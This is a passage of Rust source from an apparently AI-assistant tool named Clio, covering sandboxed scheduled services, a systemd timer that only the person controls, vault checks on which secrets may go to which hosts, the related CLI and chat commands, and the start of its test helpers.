                "npm_config_proxy",
            ] {
                env.push((k.into(), format!("http://{forward}")));
            }
            command = if clio_brain::pi::jail::FORWARDER_INSIDE {
                format!(
                    "{prefix}exec {} pi-net --listen {} --upstream {} -- bash -c {}",
                    quote(&self.exe.display().to_string()),
                    forward,
                    quote(&p.socket().display().to_string()),
                    quote(s.command)
                )
            } else {
                format!("{prefix}exec bash -c {}", quote(s.command))
            };
            Some(p)
        };
        let mut masks = control;
        // The whole home: its sockets (what starts programs: a process manager, a terminal
        // multiplexer) and its credentials; `/run`: the person's D-Bus (`systemd-run --user`
        // would start something outside the jail), Docker's socket and the vault's sockets; and
        // the rest of the machine's data (`/var`, `/srv`, `/opt`, `/mnt`, `/media`, `/root`, every
        // home): sites, databases, backups. The version folder, the declared paths, the proxy
        // folder, Node and the `clio` binary are windows.
        masks.extend([d.home.clone(), PathBuf::from("/run")]);
        masks.extend(sv::HIDDEN_ROOTS.iter().map(PathBuf::from));
        let job = ServiceRun {
            job: HostJob {
                command,
                cwd: s.cwd.clone(),
                home: s.home.clone(),
                network: false,
                timeout: Some(Duration::from_secs(s.seconds)),
                max_output: sv::TAIL_BYTES * 4,
                masks,
                shows,
                read_only: false,
                sockets: false,
                login: true,
                env: vec![],
                binds: vec![],
                holds: vec![],
                views: vec![],
            },
            writable,
            cpu_percent: s.cpu_percent,
            memory_mb: s.memory_mb,
            env,
            // A service runs with nobody waiting; an MCP server's npm, probe and calls are waited on.
            nice: s.tool != "mcp",
            egress,
        };
        Ok(Prepared::Ready {
            job,
            input,
            scrub,
            proxy,
        })
    }
}

/// `<services>/locks/<file>`, opened (not taken).
pub(crate) fn lock_file(root: &Path, file: &str) -> Res<fs::File> {
    let locks = root.join("locks");
    mkdir_private(&locks)?;
    let lp = locks.join(file);
    fs::OpenOptions::new()
        .create(true)
        .truncate(false)
        .write(true)
        .mode(0o600)
        .open(&lp)
        .map_err(|e| io_err(&lp, &e))
}

/// Whether `name` runs now from the timer: on, due by its schedule, and not waiting for the
/// vault or a secret since less than `WAIT_RETRY_MS`. `Err`: its manifest does not read.
fn due_now(root: &Path, name: &str, now: i64) -> Res<bool> {
    let Some(rec) = sv::record(root, name) else {
        return Ok(false);
    };
    if rec["enabled"] != serde_json::Value::Bool(true) {
        return Ok(false);
    }
    let m = sv::current_manifest(root, &rec).ok_or("its manifest does not read")?;
    let runs = sv::runs(root, name);
    if runs
        .last()
        .is_some_and(|l| l.outcome == "waiting" && now - l.start_ms < WAIT_RETRY_MS)
    {
        return Ok(false);
    }
    Ok(sv::due(
        &m.schedule,
        sv::last_start(&runs),
        sv::since_of(&rec),
        now,
        sv::local_offset(now),
    ))
}

/// The services that are on, each with when it runs next (now, when it is due now; not before
/// its retry, when it waits for the vault or a secret), soonest first: what the panel shows.
pub(crate) fn next_runs(d: &Dirs, now: i64) -> Vec<(String, i64)> {
    let root = root(d);
    let mut out: Vec<(String, i64)> = skills::records(&root)
        .into_iter()
        .filter_map(|r| {
            let rec = sv::record(&root, &r.name)?;
            if rec["enabled"] != serde_json::Value::Bool(true) {
                return None;
            }
            let m = sv::current_manifest(&root, &rec)?;
            let runs = sv::runs(&root, &r.name);
            let next = sv::next_ms(
                &m.schedule,
                sv::last_start(&runs),
                sv::since_of(&rec),
                now,
                sv::local_offset(now),
            );
            let next = next.unwrap_or(now);
            // Waiting for the vault or a secret: tried again only after `WAIT_RETRY_MS`.
            let next = runs
                .last()
                .filter(|l| l.outcome == "waiting")
                .map_or(next, |l| next.max(l.start_ms.saturating_add(WAIT_RETRY_MS)));
            Some((r.name, next))
        })
        .collect();
    out.sort_by(|a, b| a.1.cmp(&b.1).then_with(|| a.0.cmp(&b.0)));
    out
}

/// Everything due now (`clio services run-due`, from the timer). With scopes (the launcher's
/// `systemd-run`), each in its own, not waited for: a slow one holds up no other, and its lock
/// keeps two runs of it apart. Else, or when its scope does not start, one after the other.
pub fn run_due(runner: &Runner<'_>, now: i64) -> Vec<String> {
    let root = root(runner.dirs);
    let mut out = vec![];
    for r in skills::records(&root) {
        match due_now(&root, &r.name, now) {
            Ok(true) => {}
            Ok(false) => continue,
            Err(e) => {
                out.push(format!("{}: {e}", r.name));
                continue;
            }
        }
        // An agent service runs only in a scope stopped from outside past its time: it never
        // holds the timer up.
        let agent = sv::record(&root, &r.name)
            .and_then(|rec| sv::current_manifest(&root, &rec))
            .and_then(|m| m.agent);
        let stop_after = agent.as_ref().map(|a| a.limits.seconds.saturating_add(300));
        if let Some(sr) = runner.jail.scope() {
            match super::outside::start_detached(
                sr,
                stop_after,
                &runner.exe,
                &["services", "run-timer", &r.name],
            ) {
                Ok(()) => {
                    out.push(format!("{}: started in a scope of its own", r.name));
                    continue;
                }
                Err(e) if agent.is_some() => {
                    notice_once(&root, &r.name, &format!("its scope did not start: {e}"));
                    out.push(format!("{}: {e}", r.name));
                    continue;
                }
                Err(e) => eprintln!("clio services: «{}»: {e}; it runs here", r.name),
            }
        } else if agent.is_some() {
            notice_once(&root, &r.name, &no_scope());
            out.push(format!("{}: {}", r.name, no_scope()));
            continue;
        }
        out.push(match runner.run_checked(&r.name, "timer", Some(now)) {
            Ok(Some(x)) => format!("{}: {}", r.name, x.outcome),
            Ok(None) => format!("{}: skipped, a run of it is still going", r.name),
            Err(e) => format!("{}: {e}", r.name),
        });
    }
    out
}

// ---- the timer ------------------------------------------------------------------------------

/// Why the timer is not set up, in words for the person and the model: the timer is the
/// person's, and only their own `clio` sets it up, never the model; "clio services enable" only
/// when the person turned it off.
fn timer_off_words(d: &Dirs) -> &'static str {
    if timer_kept_off(d) {
        "the services timer is off: the person turned it off with clio services disable, so nothing runs by itself until they run clio services enable"
    } else {
        "the services timer is not set up, so nothing runs by itself: it is the person's, and their own clio sets it up when a chat opens where the system's scheduler runs for their user (never the model); it could not here (clio doctor says why)"
    }
}

/// Most a chat's opening waits for the timer to be set up: past it the chat opens, and the
/// setting up goes on beside it (a slow or hung user manager never holds a chat).
const CHAT_WAIT: Duration = Duration::from_secs(2);

/// When the person's chat opens: sets the timer up unless the person turned it off or this
/// machine has no systemd user manager; one line when it did (within [`CHAT_WAIT`]), else
/// nothing.
pub fn ensure_timer(d: &Dirs) -> Option<String> {
    // A debug build (tests, a checkout) never points the person's timer at itself, nor reaches
    // their user manager: only a fake systemctl (`CLIO_TEST_SYSTEM`).
    if cfg!(debug_assertions) && super::setup::test_system().is_none() {
        return None;
    }
    ensure_timer_within(d, exe().ok()?, super::timer::tool()?, CHAT_WAIT)
}

/// [`ensure_timer_in`] on a thread of its own, waited for at most `wait`.
fn ensure_timer_within(d: &Dirs, exe: PathBuf, sc: PathBuf, wait: Duration) -> Option<String> {
    let (tx, rx) = std::sync::mpsc::channel();
    let d = d.clone();
    std::thread::spawn(move || {
        let _ = tx.send(ensure_timer_in(&d, &exe, Some(&sc)));
    });
    rx.recv_timeout(wait).ok().flatten()
}

pub(crate) fn ensure_timer_in(d: &Dirs, exe: &Path, tool: Option<&Path>) -> Option<String> {
    let sc = tool?;
    if timer_kept_off(d) {
        return None;
    }
    // Another clio setting it up (a second chat opening): it is that one's.
    let lock = timer_lock(d).ok()?;
    if !crate::cli::lock_soon(&lock) || timer_kept_off(d) || super::timer::on(&d.home, Some(sc)) {
        return None;
    }
    // No user manager to answer (a container, a session without systemd): nothing is written.
    super::timer::ready(sc).then_some(())?;
    set_up_held(d, exe, sc).ok()?;
    Some("the services timer is on now: services and rounds run by themselves (clio services disable turns it off)".into())
}

/// `<data>/services/timer.lock`: held while one of the person's clio processes sets the timer
/// up or the person turns it on or off, so one's rollback never stops what another started.
fn timer_lock(d: &Dirs) -> Res<fs::File> {
    let root = root(d);
    mkdir_private(&root)?;
    let p = root.join("timer.lock");
    fs::OpenOptions::new()
        .create(true)
        .truncate(false)
        .write(true)
        .mode(0o600)
        .open(&p)
        .map_err(|e| io_err(&p, &e))
}

/// [`timer_lock`], waited for a minute at most.
fn timer_locked(d: &Dirs) -> Res<fs::File> {
    let f = timer_lock(d)?;
    if clio_toolhost::locks::try_lock(&f, false, Duration::from_secs(60)) {
        Ok(f)
    } else {
        Err("another clio is setting the services timer up: try again in a minute".into())
    }
}

/// Sets the timer up (installer, `clio update`): under its lock, and what was written goes when
/// systemd cannot start it.
pub(crate) fn set_up(d: &Dirs, exe: &Path, sc: &Path) -> Res<Vec<String>> {
    let _lock = timer_locked(d)?;
    set_up_held(d, exe, sc)
}

/// [`set_up`] with the lock held: the one rollback (the unit files go, the timer is stopped).
fn set_up_held(d: &Dirs, exe: &Path, sc: &Path) -> Res<Vec<String>> {
    let r = super::timer::enable_in(&d.home, exe, Some(sc));
    if r.is_err() {
        let _ = super::timer::disable_in(&d.home, Some(sc));
    }
    r
}

/// The person's `enable`: their choice of off is forgotten first, then the timer is set up.
fn enable(d: &Dirs, exe: &Path, tool: Option<&Path>) -> Res<Vec<String>> {
    let p = root(d).join(KEPT_OFF);
    match fs::remove_file(&p) {
        Ok(()) => {}
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => return Err(io_err(&p, &e)),
    }
    let _lock = timer_locked(d)?;
    super::timer::enable_in(&d.home, exe, tool)
}

/// The person's `disable`: their choice is kept first (nothing sets it up again), then the timer
/// goes.
fn disable(d: &Dirs, tool: Option<&Path>) -> Res<Vec<String>> {
    mkdir_private(&root(d))?;
    write_private(
        &root(d).join(KEPT_OFF),
        b"the person turned the services timer off: clio services enable turns it on\n",
    )?;
    let _lock = timer_locked(d)?;
    super::timer::disable_in(&d.home, tool)
}

/// The person's `enable` (`on`) or `disable` of the services timer: what it says.
pub(crate) fn timer_set(d: &Dirs, on: bool) -> Res<Vec<String>> {
    if on {
        enable(d, &exe()?, super::timer::tool().as_deref())
    } else {
        disable(d, super::timer::tool().as_deref())
    }
}

fn exe() -> Res<PathBuf> {
    std::env::current_exe().map_err(|e| e.to_string())
}

/// Draft time (S-69): a secret of `m` the vault, as it is now, does not let go to one of `m`'s
/// hosts (the run could send it to any of them), and why; `None` when it lets each go to all, or
/// cannot say yet (not running, locked, the secret not stored: each run then waits until it can).
pub fn secret_hosts_refused(d: &Dirs, m: &Manifest) -> Option<String> {
    let g = super::vault::gateway_socket(d).ok()?;
    secret_hosts_refused_by(&VaultClient::new(&g), m)
}

fn secret_hosts_refused_by(vault: &VaultClient, m: &Manifest) -> Option<String> {
    for s in &m.secrets {
        for h in &m.network {
            let host = sv::host_of(h);
            if let Err(VaultError::Denied(_)) = vault.check(
                &s.name,
                "service",
                Some(host),
                &format!("service:{}", m.name),
            ) {
                return Some(format!(
                    "the secret {} may not go to {host}, and the service could send it to every host in network: declare only hosts the vault lets that secret go to, or ask with request_secret for a secret under another name bound to service:{host}, and declare that one",
                    s.name
                ));
            }
        }
    }
    None
}

/// For `clio doctor`: services are on, and bwrap is missing or the timer is not active.
pub fn timer_warning(d: &Dirs) -> Option<String> {
    let on = skills::records(&root(d))
        .iter()
        .filter(|r| r.enabled)
        .count();
    if on == 0 {
        return None;
    }
    if let Err(e) = service_jail() {
        return Some(crate::tr!(
            "los servicios están encendidos pero no pueden correr: {e}",
            "services are on but cannot run: {e}"
        ));
    }
    (!timer_active(&d.home)).then(|| {
        let (s, are, run) = if on == 1 {
            ("", "is", "corre")
        } else {
            ("s", "are", "corren")
        };
        crate::tr!(
            "{on} servicio{s} encendido{s}, pero el temporizador no está activo: no {run} (clio services enable)",
            "{on} service{s} {are} on, but the timer is not active: they do not run (clio services enable)"
        )
    })
}

/// Whether the services timer runs: its two files are there and the person's systemd says it is
/// active (not asked when the files are missing).
pub(crate) fn timer_active(home: &Path) -> bool {
    super::timer::on(home, super::timer::tool().as_deref())
}

// ---- the person's commands ------------------------------------------------------------------

pub(crate) fn list_lines(d: &Dirs) -> Vec<String> {
    let root = root(d);
    let now = now_ms();
    let mut out: Vec<String> = sv::status_list(&root, now, sv::local_offset(now))
        .lines()
        .map(super::tui::sanitize::line)
        .collect();
    let notices = recent_notices(&root, 5);
    if !notices.is_empty() {
        out.push(String::new());
        out.push(super::words::pick("avisos recientes:", "recent notices:").into());
        out.extend(notices.iter().map(|n| {
            format!(
                "{} UTC {}",
                super::stamp(n.at_ms),
                notice_line(n, "service")
            )
        }));
    }
    if !skills::records(&root).is_empty() && !super::timer::files_exist(&d.home) {
        out.push(String::new());
        out.push(timer_off_words(d).into());
    }
    out
}

pub(crate) fn show_lines(d: &Dirs, name: &str) -> Res<Vec<String>> {
    let root = root(d);
    let rec = sv::record(&root, name).ok_or_else(|| format!("there is no service «{name}»"))?;
    let now = now_ms();
    let mut out: Vec<String> = sv::status_one(&root, &rec, now, sv::local_offset(now))
        .lines()
        .map(super::tui::sanitize::line)
        .collect();
    let r = skills::record(&root, name).ok_or("no record")?;
    let (main, files) = read_tree(&skills::version_dir(&root, name, r.current), sv::MANIFEST)?;
    out.push(String::new());
    for (path, text) in std::iter::once((sv::MANIFEST, main.as_str()))
        .chain(files.iter().map(|f| (f.path.as_str(), f.content.as_str())))
    {
        out.push(format!("--- {path} ---"));
        out.extend(
            super::tui::sanitize::multiline(text)
                .lines()
                .map(str::to_owned),
        );
    }
    Ok(out)
}

pub(crate) fn logs_lines(d: &Dirs, name: &str) -> Res<Vec<String>> {
    let root = root(d);
    sv::record(&root, name).ok_or_else(|| format!("there is no service «{name}»"))?;
    let now = now_ms();
    let offset = sv::local_offset(now);
    let runs = sv::runs(&root, name);
    if runs.is_empty() {
        return Ok(vec![format!("«{name}» has not run yet")]);
    }
    let mut out = vec![];
    for r in runs.iter().rev() {
        out.push(super::tui::sanitize::line(&format!(
            "{} · v{} · by {}{}",
            sv::run_line(r, now, offset),
            r.version,
            r.by,
            if r.limits.is_empty() {
                String::new()
            } else {
                format!(" · {} limits", r.limits)
            }
        )));
        out.extend(
            r.tail
                .lines()
                .map(|l| format!("  {}", super::tui::sanitize::line(l))),
        );
        out.extend(agent_run_lines(d, r));
    }
    Ok(out)
}

/// At most this many files, and this many refusals, of one agent run in `logs`.
const LOGGED: usize = 10;

/// What an agent service's run left: the first line of its report, each file it wrote, each
/// refusal, and where the whole report is.
fn agent_run_lines(d: &Dirs, r: &Run) -> Vec<String> {
    use super::tui::sanitize::line;
    let mut out = vec![];
    if let Some(first) = r.report.lines().map(str::trim).find(|l| !l.is_empty()) {
        out.push(format!(
            "  report: {}",
            line(&clio_brain::pi::round::cap(first, 300))
        ));
    }
    for (what, all) in [("wrote", &r.files), ("refused", &r.refused)] {
        out.extend(
            all.iter()
                .take(LOGGED)
                .map(|x| format!("  {what}: {}", line(x))),
        );
        if all.len() > LOGGED {
            out.push(format!("  {what}: and {} more", all.len() - LOGGED));
        }
    }
    if let (Some(id), false) = (&r.run, r.report.is_empty()) {
        out.push(format!(
            "  whole report: {}",
            line(&d.runs.join(id).join("report.md").display().to_string())
        ));
    }
    out
}

/// Why a service never runs under the systemd launcher (S-69).
const NOT_SYSTEMD: &str = "services run only under bwrap: the systemd launcher gives no private pid \
namespace on this systemd (PrivatePIDs needs 257), so a service could reach Clio's data and the \
vault's sockets through another process's /proc/<pid>/root";

/// The launcher a service runs under: the jailed one (bwrap, whose own pid namespace and /proc
/// hide every other process; Seatbelt on macOS), or a refusal that says why.
pub(crate) fn service_jail() -> Res<HostJail> {
    HostJail::with(clio_node::Launcher::JAILED)
        .map(HostJail::with_user_scopes)
        .map_err(|e| format!("{NOT_SYSTEMD}; and bwrap: {e}"))
}

/// Runs `name` now through the runner (`by`: `person`, or `clio` when the model asked).
pub(crate) fn run_by(d: &Dirs, name: &str, by: &str) -> Res<Option<Run>> {
    let jail = service_jail()?;
    Runner::new(d, &jail)?.run(name, by)
}

/// What starting a service for the person or for Clio came to.
pub(crate) enum Went {
    /// Run here: `None` when a run of it is still going.
    Ran(Option<Box<Run>>),
    /// An agent service, started in the background: what to say.
    Background(String),
}

/// `by` (`person` or `clio`) runs `name` now: a command service runs here (`run_by`); an agent
/// service starts in the background, in a scope of its own that systemd stops past its time (as
/// `run-due` starts it; `clio services run-now <name> --by <by>` takes its locks), and its result
/// is a notice at the next chat (S-78). Without `systemd-run` it is refused (`NO_SCOPE`).
pub(crate) fn run_for(d: &Dirs, name: &str, by: &str) -> Res<Went> {
    let jail = service_jail().ok();
    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
    run_for_with(d, name, by, jail.as_ref().and_then(|j| j.scope()), &exe)
}

/// `run_for`, with `systemd_run` the scopes' launcher (`None`: there is none) and `exe` the
/// program the scope runs.
pub(crate) fn run_for_with(
    d: &Dirs,
    name: &str,
    by: &str,
    systemd_run: Option<&Path>,
    exe: &Path,
) -> Res<Went> {
    let root = root(d);
    let agent = sv::record(&root, name)
        .and_then(|rec| sv::current_manifest(&root, &rec))
        .and_then(|m| m.agent);
    let Some(a) = agent else {
        return run_by(d, name, by).map(|r| Went::Ran(r.map(Box::new)));
    };
    let sr = systemd_run.ok_or_else(|| format!("«{name}»: {}", no_scope()))?;
    // What the detached run would find: said now, as the in-process path says it.
    let r = skills::record(&root, name).ok_or_else(|| format!("there is no service «{name}»"))?;
    if !r.enabled {
        return Err(format!(
            "«{name}» is off ({}): clio services on {name}",
            r.off.as_deref().unwrap_or("off")
        ));
    }
    if !crate::cli::lock_soon(&lock_file(&root, &format!("{name}.lock"))?) {
        return Ok(Went::Ran(None));
    }
    if !crate::cli::lock_soon(&lock_file(&root, AGENT_LOCK)?) {
        return Err(format!(
            "another agent service is running now: ask for «{name}» again when it ends"
        ));
    }
    let stop_after = Some(a.limits.seconds.saturating_add(300));
    super::outside::start_detached(
        sr,
        stop_after,
        exe,
        &["services", "run-now", name, "--by", by],
    )?;
    Ok(Went::Background(format!(
        "«{name}» started in the background; its result comes as a notice"
    )))
}

pub(crate) fn run_now(d: &Dirs, name: &str) -> Res<String> {
    let jail = service_jail().ok();
    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
    run_now_with(d, name, jail.as_ref().and_then(|j| j.scope()), &exe)
}

/// The person's `run`, said.
fn run_now_with(d: &Dirs, name: &str, systemd_run: Option<&Path>, exe: &Path) -> Res<String> {
    Ok(match run_for_with(d, name, "person", systemd_run, exe)? {
        Went::Background(said) => said,
        Went::Ran(None) => format!("«{name}» is running already: nothing was started"),
        Went::Ran(Some(r)) => {
            let mut s = format!(
                "«{name}»: {}",
                sv::run_line(&r, now_ms(), sv::local_offset(now_ms()))
            );
            if !r.tail.is_empty() {
                s.push('\n');
                s.push_str(&r.tail);
            }
            s
        }
    })
}

/// `clio services [list|show|on|off|undo|remove|run|logs|enable|disable|daemon|run-due]`. The person's:
/// never the model's.
pub fn cmd(d: &Dirs, args: &[String]) -> Res<()> {
    let root = root(d);
    let name = || {
        args.get(1).cloned().ok_or_else(|| {
            crate::tr!(
                "clio services {} <nombre>",
                "clio services {} <name>",
                args[0]
            )
        })
    };
    let print = |v: Vec<String>| -> Res<()> {
        for l in v {
            println!("{l}");
        }
        Ok(())
    };
    match args.first().map(String::as_str) {
        None | Some("list") => {
            print(list_lines(d))?;
            println!(
                "\n{}",
                super::words::pick(
                    "clio services show|on|off|undo|remove|run|logs <nombre> · enable|disable",
                    "clio services show|on|off|undo|remove|run|logs <name> · enable|disable"
                )
            );
            Ok(())
        }
        Some("show") => print(show_lines(d, &name()?)?),
        Some("logs") => print(logs_lines(d, &name()?)?),
        Some("off") => say(skills::set_enabled_in(
            &root,
            Kind::Service,
            &name()?,
            false,
            skills::OFF_BY_PERSON,
        )),
        Some("on") => say(skills::set_enabled_in(
            &root,
            Kind::Service,
            &name()?,
            true,
            "",
        )),
        Some("undo") => say(skills::undo_in(&root, Kind::Service, &name()?)),
        Some("run") => say(run_now(d, &name()?)),
        Some("remove") => {
            let n = name()?;
            sv::record(&root, &n).ok_or_else(|| {
                crate::tr!("no hay ningún servicio «{n}»", "there is no service «{n}»")
            })?;
            if !args.iter().any(|a| a == "--yes")
                && !super::apply::confirm(&crate::tr!(
                    "¿quitar el servicio «{n}»? deja de correr; sus versiones se guardan en removed/",
                    "remove the service «{n}»? it stops running; its versions are kept in removed/"
                ))
            {
                println!(
                    "{}",
                    super::words::pick("no se quitó nada", "nothing was removed")
                );
                return Ok(());
            }
            say(skills::remove_in(&root, Kind::Service, &n))
        }
        Some("enable") => print(timer_set(d, true)?),
        Some("disable") => print(timer_set(d, false)?),
        Some("daemon") => print(super::timer::daemon(
            &exe()?,
            args.iter().any(|a| a == "--plist"),
        )?),
        // The person kept the timer off: a LaunchDaemon (root's, which Clio cannot remove) runs
        // nothing.
        Some("run-due") if timer_kept_off(d) => Ok(()),
        Some("run-due") => {
            // The sealed vault first (S-80): the round and the services may need its keys.
            if let Some(line) =
                super::vault::open_unattended(d, super::outside::tool().as_deref(), &exe()?)
            {
                println!("{line}");
            }
            // A turn a restart cut goes on under bypass (S-81) and a due wake runs (S-82), one
            // run in all, before the round.
            for line in super::away::due(d, super::outside::tool().as_deref(), &exe()?, now_ms()) {
                println!("{line}");
            }
            // A round next: it needs no service jail, and it is started, never waited for.
            print(super::round::run_due(d, now_ms()))?;
            // What the person's own Claude Code has that Clio does not yet (S-97).
            print(super::own_claude::run_due(d, now_ms()))?;
            // And what is watched for the person, by code alone (S-93).
            print(super::watch::run_due(d, now_ms()))?;
            let jail = service_jail()?;
            let runner = Runner::new(d, &jail)?;
            print(run_due(&runner, now_ms()))
        }
        // One service from `run-due`, in its own scope: only if it is still due.
        Some("run-timer") => {
            let n = name()?;
            let jail = service_jail()?;
            let runner = Runner::new(d, &jail)?;
            match runner.run_checked(&n, "timer", Some(now_ms()))? {
                Some(r) => println!("{n}: {}", r.outcome),
                None => println!("{n}: not due, or a run of it is still going"),
            }
            Ok(())
        }
        // One look of what is watched, from `run-due`, in its own scope.
        Some("run-watch") => {
            println!("{}", super::watch::run(d, &name()?)?);
            Ok(())
        }
        // The person's `run` of an agent service, in its own scope (`run_now`): not only if due.
        Some("run-now") => {
            let n = name()?;
            let by = match args.get(2..) {
                Some([]) | None => "person",
                Some([f, by]) if f == "--by" && matches!(by.as_str(), "person" | "clio") => by,
                _ => return Err("clio services run-now <name> [--by person|clio]".into()),
            };
            let jail = service_jail()?;
            match Runner::new(d, &jail)?.run(&n, by)? {
                Some(r) => println!("{n}: {}", r.outcome),
                None => println!("{n}: a run of it is still going"),
            }
            Ok(())
        }
        // An agent service's trial, from the person's first yes (`agent_service::start_trial`).
        Some("trial") => super::agent_service::trial_main(d, &name()?),
        Some(other) => Err(crate::tr!(
            "clio services: no conozco {other:?} (list, show, on, off, undo, remove, run, logs, enable, disable, run-due, run-timer, run-watch, run-now, trial)",
            "clio services: unknown {other:?} (list, show, on, off, undo, remove, run, logs, enable, disable, run-due, run-timer, run-watch, run-now, trial)"
        )),
    }
}

/// `/services [...]` in the chat: the same as `clio services`, in a box. A removal reaches here
/// only after the person said yes to it.
pub fn chat_command(d: &Dirs, args: &str) -> Res<super::tui::commands::Modal> {
    let root = root(d);
    let w: Vec<&str> = args.split_whitespace().collect();
    let (title, lines) = match w.as_slice() {
        [] | ["list"] => ("services", list_lines(d)),
        ["show", n] => ("service", show_lines(d, n)?),
        ["logs", n] => ("service runs", logs_lines(d, n)?),
        [verb, ..] => {
            let done = match w.as_slice() {
                ["off", n] => {
                    skills::set_enabled_in(&root, Kind::Service, n, false, skills::OFF_BY_PERSON)?
                }
                ["on", n] => skills::set_enabled_in(&root, Kind::Service, n, true, "")?,
                ["undo", n] => skills::undo_in(&root, Kind::Service, n)?,
                ["remove", n, "--yes"] => skills::remove_in(&root, Kind::Service, n)?,
                ["run", n] => run_now(d, n)?,
                ["enable"] => enable(d, &exe()?, super::timer::tool().as_deref())?.join("\n"),
                ["disable"] => disable(d, super::timer::tool().as_deref())?.join("\n"),
                _ => return Err(format!("/services: unknown {verb:?}; {FOOT}")),
            };
            let mut l: Vec<String> = super::tui::sanitize::multiline(&done)
                .lines()
                .map(str::to_owned)
                .collect();
            l.push(String::new());
            l.extend(list_lines(d));
            ("services", l)
        }
    };
    let mut m = super::tui::commands::Modal::text(title, lines);
    m.foot = Some(FOOT.into());
    Ok(m)
}

const FOOT: &str = "/services show|on|off|undo|remove|run|logs <name> · enable|disable";

fn say(r: Res<String>) -> Res<()> {
    println!("{}", r?);
    Ok(())
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
pub(crate) mod tests {
    use std::os::unix::fs::PermissionsExt;
    use std::sync::Arc;
    use std::time::Instant;

    use clio_core::SystemClock;
    use clio_node::Launcher;
    use clio_vault::{Dest, Scope, SecretSpec, Vault};
    use serde_json::json;
    use tempfile::TempDir;

    use super::*;

    // S-82: `run-due`'s scopes start through the machine's `systemd-run`; a test's double only in a
    // debug build that is told so, and a release build never reads the variable.

    /// Not under `/tmp`: a run's `/tmp` is its own, and what it must see (the fake forwarder) has
    /// to be outside it. Short enough for the proxy's socket path.
    pub(crate) fn tmp() -> TempDir {
        // A checkout's own path can be too long for the proxy's socket: `/var/tmp` is short.
        TempDir::new_in("/var/tmp").unwrap()
    }

    /// `Runner::run`, for a run that must happen: a test thread's child forked meanwhile holds
    /// the lock file's descriptor until it execs, and `run` then says it is still going.
    fn run_now(r: &Runner<'_>, name: &str, by: &str) -> Run {
        for _ in 0..100 {
            if let Some(x) = r.run(name, by).unwrap() {
                return x;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        panic!("«{name}» is still locked after 2 s");
    }

    // S-68: no service is given the enabled skills, wherever the person keeps Clio's data.
    #[test]
    fn a_service_may_not_write_the_enabled_skills() {
        let t = tmp();
        let mut d = dirs_in(&t.path().canonicalize().unwrap());
        d.data = d.home.join("store/clio");
        let live = crate::cli::skills::live(&d);
        fs::create_dir_all(&live).unwrap();
        let p = live.to_string_lossy();
        assert_eq!(sv::write_refused(&p, &d.home, &d.control()), None);
        assert!(sv::write_refused(&p, &d.home, &d.closed()).is_some());
    }

    pub(crate) fn dirs_in(root: &Path) -> Dirs {
        // Resolved: on macOS `/var` is a link to `/private/var`, and a link is never a path a
        // service may name.
        let root = &root.canonicalize().unwrap();
        let data = root.join("data");
        for p in [
            &data,
            &root.join("home"),
            &root.join("config"),
            &root.join("run/clio"),
        ] {
            mkdir_private(p).unwrap();
        }
        Dirs {
            config: root.join("config"),
            runs: data.join("runs"),
            data,
            runtime: Some(root.join("run/clio")),
            home: root.join("home"),
        }
    }

    pub(crate) fn manifest(name: &str, command: &str) -> Manifest {
        Manifest {
            name: name.into(),
            description: format!("The test service {name}."),
            schedule: sv::Schedule {
                every: "1h".into(),
                at: None,
            },
            command: command.into(),
            verify: "bash run.sh && test -s \"$CLIO_STATE_DIR/n\"".into(),
            network: vec![],
            secrets: vec![],
            writes: vec![],
            reads: vec![],
            limits: sv::Limits {
                cpu_percent: 50,
                memory_mb: 512,
                seconds: 20,
            },
            agent: None,
        }
    }

    /// Set aside as the chat does after a review (an agent service: as its trial does, for
    /// its keep box), then approved as the person does.
    fn set_aside(d: &Dirs, m: &Manifest, files: &[SkillFile]) -> clio_toolhost::pending::Pending {
        let md = sv::compose(m);
        let mut args = json!({"name": m.name, "description": m.description, "skill_md": md,
            "files": files, "sha256": clio_toolhost::skills::digest(&md, files), "draft": "s1",
            "update": false, "verdict": "passes", "notes": "verdict: passes"});
        if sv::is_agent(m) {
            args["trial"] = crate::cli::agent_service::tests::tried_in(d, m).into();
            args["verdict"] = "tried".into();
        }
        clio_toolhost::pending::set_aside_service(
            &super::super::pending::state(d),
            "r1",
            "s",
            args,
            "a service always waits for your approval",
        )
        .unwrap()
    }

    pub(crate) fn approve(d: &Dirs, m: &Manifest, files: &[SkillFile]) {
        let p = set_aside(d, m, files);
        super::super::pending::approve(d, &p.id).unwrap();
    }

    /// `bwrap`, if it runs here.
    pub(crate) fn bwrap() -> Option<HostJail> {
        let h = HostJail::with(Launcher::Bwrap).ok()?;
        let t = tmp();
        if t.path().starts_with("/tmp") {
            eprintln!("SKIPPED (the build folder is under /tmp, which a run does not see)");
            return None;
        }
        let j = HostJob {
            command: "true".into(),
            cwd: t.path().into(),
            home: t.path().into(),
            network: false,
            timeout: Some(Duration::from_secs(10)),
            max_output: 1024,
            masks: vec![],
            shows: vec![],
            read_only: false,
            sockets: false,
            login: true,
            env: vec![],
            binds: vec![],
            holds: vec![],
            views: vec![],
        };
        match h.run(&j) {
            Ok(o) if o.success() => Some(h),
            r => {
                eprintln!("SKIPPED (bwrap cannot start here, nothing was tested): {r:?}");
                None
            }
        }
    }

    /// A runner on `d` whose `clio pi-net` is a stand-in that runs the command after `--` (the
    /// forwarder itself is tested with the proxy).
    pub(crate) fn runner<'a>(d: &'a Dirs, jail: &'a HostJail, root: &Path) -> Runner<'a> {
        let fake = root.join("fake-clio");
        fs::write(&fake, "#!/bin/sh\nwhile [ \"$#\" -gt 0 ] && [ \"$1\" != \"--\" ]; do shift; done\nshift\nexec \"$@\"\n").unwrap();
        fs::set_permissions(&fake, fs::Permissions::from_mode(0o755)).unwrap();
        Runner {
            dirs: d,
            jail,
            exe: fake,
            gateway: Some(d.runtime.clone().unwrap().join("vault-gateway.sock")),
            proxy_parent: d.runtime.clone().unwrap(),
        }
    }

    fn everything(root: &Path) -> String {
        let mut out = String::new();
        let mut todo = vec![root.to_path_buf()];
        while let Some(x) = todo.pop() {
            for e in fs::read_dir(&x).into_iter().flatten().flatten() {
                let p = e.path();
                if p.is_dir() {
                    todo.push(p);
                } else {
                    out.push_str(&String::from_utf8_lossy(&fs::read(&p).unwrap_or_default()));
                }
            }
        }
        out
    }

    // S-69: a service is registered only by the person's approval of what was reviewed and
    // shown: a changed item, a different text, or a write path that is not allowed registers
    // nothing.
    #[test]
    fn a_service_registers_only_by_the_persons_approval_and_exactly_as_shown() {
        let t = tmp();
        let d = dirs_in(t.path());
